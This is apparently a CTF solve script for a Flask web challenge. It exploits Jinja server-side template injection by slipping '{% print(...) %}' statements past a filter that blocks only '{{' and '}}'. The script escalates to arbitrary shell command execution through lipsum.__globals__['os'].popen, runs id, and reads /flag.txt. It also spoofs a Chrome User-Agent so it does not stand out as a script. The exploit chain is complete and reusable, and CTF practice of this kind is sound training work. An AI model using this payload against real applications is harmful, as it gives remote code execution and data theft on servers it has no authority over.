#!/usr/bin/env python3
"""
Team-Check (GlacierCTF 2026, web, 50pt)

The handler builds the response with

    team_msg = flask.render_template_string(
        f"We are unsure if {team_name} has used AI in the past."
    )

so the user-supplied team name is concatenated into the Jinja *source*, not
passed as a variable. The "security check" only rejects the two-char sequences
`{{` and `}}`:

    if "{{" in team_name or "}}" in team_name:
        return render_template('index.html')

Statement tags (`{% ... %}`) and comment tags (`{# ... #}`) are untouched. They
still reach the Jinja parser, so `{% print(...) %}` both evaluates and emits.
From there the standard Jinja RCE chain via lipsum.__globals__['os'] gives a
shell in the container (running as root), and /flag.txt is readable.

Usage:  python3 solve.py
"""
import html
import re
import requests

BASE = "https://teamcheck.web.glacierctf.com/check_team"
# A normal desktop Chrome UA. The service keys nothing off it, but there is no
# reason to announce a script either.
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")


def render(teamname):
    """Send a teamname and return the rendered verdict text.

    The verdict is rendered into an <h3 class="alert X"> tag. Jinja autoescapes
    once and the page escapes once more, so unescape twice to read the raw sunk
    output.
    """
    r = requests.get(BASE, params={"teamname": teamname},
                     headers={"User-Agent": UA}, timeout=30)
    m = re.search(r'<h3 class="alert \w+">(.*?)</h3>', r.text, re.S)
    if not m:
        return r.status_code, None
    return r.status_code, html.unescape(html.unescape(m.group(1).strip()))


def run(cmd):
    """Execute a shell command on the target via the Jinja sandbox escape."""
    payload = "{% print(lipsum.__globals__['os'].popen(" + repr(cmd) + ").read()) %}"
    _, out = render(payload)
    return out


def main():
    # 1. Confirm the sink: a plain expression is filtered, a statement is not.
    sc_filtered, out_filtered = render("{{7*7}}")
    print(f"[*] '{{{{7*7}}}}'      -> HTTP {sc_filtered}, verdict={out_filtered!r}")
    sc_stmt, out_stmt = render("{% print(7*7) %}")
    print(f"[*] '{{% print(7*7) %}}' -> HTTP {sc_stmt}, verdict={out_stmt!r}")

    if sc_stmt != 200 or not out_stmt or "49" not in out_stmt:
        # A syntax-only statement tag gives a 500 (Jinja parse error), which is
        # itself evidence the input reaches the template compiler.
        sc_err, _ = render("{%")
        print(f"[!] statement probe did not evaluate; '{{%' returns HTTP {sc_err}")
        raise SystemExit("SSTI not confirmed")

    # 2. Prove code execution.
    whoami = run("id")
    print(f"[+] id -> {whoami.strip() if whoami else None}")

    # 3. Read the flag.
    flag = run("cat /flag.txt")
    print(f"[+] /flag.txt -> {flag.strip() if flag else None}")

    if flag:
        body = flag.strip()
        found = re.search(r"gctf\{[^}]+\}", body)
        if found:
            print(f"\nFLAG: {found.group(0)}")


if __name__ == "__main__":
    main()